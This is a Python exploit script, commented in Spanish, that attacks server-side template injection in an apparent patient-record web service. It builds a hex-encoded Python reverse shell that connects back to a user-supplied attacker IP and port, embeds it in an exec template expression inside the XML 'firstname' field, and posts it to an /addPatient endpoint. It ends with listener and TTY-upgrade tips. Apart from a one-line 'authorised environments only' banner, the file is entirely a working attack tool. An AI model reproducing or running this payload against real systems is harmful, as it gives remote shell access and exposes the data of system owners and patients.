#!/usr/bin/env python3

import sys
import urllib.error
import urllib.request
from typing import Tuple


class ExplotadorSSTI:
    def __init__(self, url_objetivo: str):
        self.url_objetivo = url_objetivo

    def obtener_configuracion_atacante(self) -> Tuple[str, str]:
        print("=" * 60)
        print("CONFIGURACI�N DEL ATACANTE")
        print("=" * 60)

        ip_kali = input("Ingresa tu IP de Kali: ").strip()
        puerto_listener = input("Ingresa tu puerto del listener (ej. 4445): ").strip()

        if not ip_kali or not puerto_listener:
            print("[!] Error: Debes proporcionar IP y puerto v�lidos")
            sys.exit(1)

        return ip_kali, puerto_listener

    def generar_reverse_shell(self, ip_atacante: str, puerto: str) -> str:
        codigo_shell = f"""
            import socket,os,pty
            s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
            s.connect(("{ip_atacante}",{puerto}))
            os.dup2(s.fileno(),0)
            os.dup2(s.fileno(),1)
            os.dup2(s.fileno(),2)
            pty.spawn("/bin/bash")
            """.strip()
        return codigo_shell

    def codificar_payload_hex(self, codigo: str) -> str:
        return codigo.encode().hex()

    def construir_payload_xml(self, payload_hex: str) -> str:
        xml_datos = f"""<patient>
    <firstname>{{{{exec(bytes.fromhex("{payload_hex}").decode())}}}}</firstname>
    <lastname>pwn</lastname>
    <sender_app>pwn</sender_app>
    <timestamp>pwn</timestamp>
    <birth_date>01/01/2000</birth_date>
    <gender>pwn</gender>
</patient>""".strip()
        return xml_datos

    def enviar_exploit(self, payload_xml: str) -> bool:
        print(f"\n[*] Enviando exploit a {self.url_objetivo}...")
        print(f"[*] Tama�o del payload: {len(payload_xml)} bytes")

        peticion = urllib.request.Request(
            self.url_objetivo,
            data=payload_xml.encode("utf-8"),
            headers={
                "Content-Type": "application/xml",
                "User-Agent": "Mozilla/5.0 (Security Test)",
            },
        )

        try:
            with urllib.request.urlopen(peticion, timeout=5) as respuesta:
                print(f"[*] C�digo de respuesta: {respuesta.status}")
        except urllib.error.URLError:
            print(
                "[+] Petici�n enviada (conexi�n cerrada/timeout - posible shell activa)"
            )
            print("[+] Verifica el puerto configurado para escuchar")
            return True
        except Exception as e:
            print(f"[!] Excepci�n: {type(e).__name__}: {e}")
            print(
                "[+] Si la conexi�n se reseteo, verifica el puerto donde estas escuchando!"
            )
            return True

        return True

    def ejecutar(self):
        print("\n" + "=" * 60)
        print("EXPLOTADOR SSTI - REVERSE SHELL")
        print("=" * 60)
        print("ADVERTENCIA: Solo para uso en entornos autorizados")
        print("=" * 60 + "\n")

        ip_kali, puerto = self.obtener_configuracion_atacante()

        print(f"\n[*] Generando reverse shell para {ip_kali}:{puerto}...")
        codigo_shell = self.generar_reverse_shell(ip_kali, puerto)

        print("[*] Codificando payload en hexadecimal...")
        payload_hex = self.codificar_payload_hex(codigo_shell)

        print("[*] Construyendo payload XML...")
        payload_xml = self.construir_payload_xml(payload_hex)

        print(f"\n[DEBUG] Longitud del payload hex: {len(payload_hex)} caracteres")

        exito = self.enviar_exploit(payload_xml)

        if exito:
            print("\n" + "=" * 60)
            print("[] EXPLOIT EJECUTADO")
            print("=" * 60)
            print("Pasos siguientes:")
            print(f" 1. Verifica tu puerto: nc -lvnp {puerto}")
            print(
                "  2. Si obtuviste shell, ejecuta: python3 -c 'import pty;pty.spawn(\"/bin/bash\")'"
            )
            print("  3. Mejora el TTY con: export TERM=xterm")
            print("=" * 60 + "\n")


def main():
    URL_OBJETIVO = "http://127.0.0.1:54321/addPatient"
    explotador = ExplotadorSSTI(URL_OBJETIVO)

    try:
        explotador.ejecutar()
    except KeyboardInterrupt:
        print("\n\n[!] Exploit cancelado por el usuario")
        sys.exit(0)
    except Exception as e:
        print(f"\n[!] Error fatal: {e}")
        sys.exit(1)


if __name__ == "__main__":
    main()
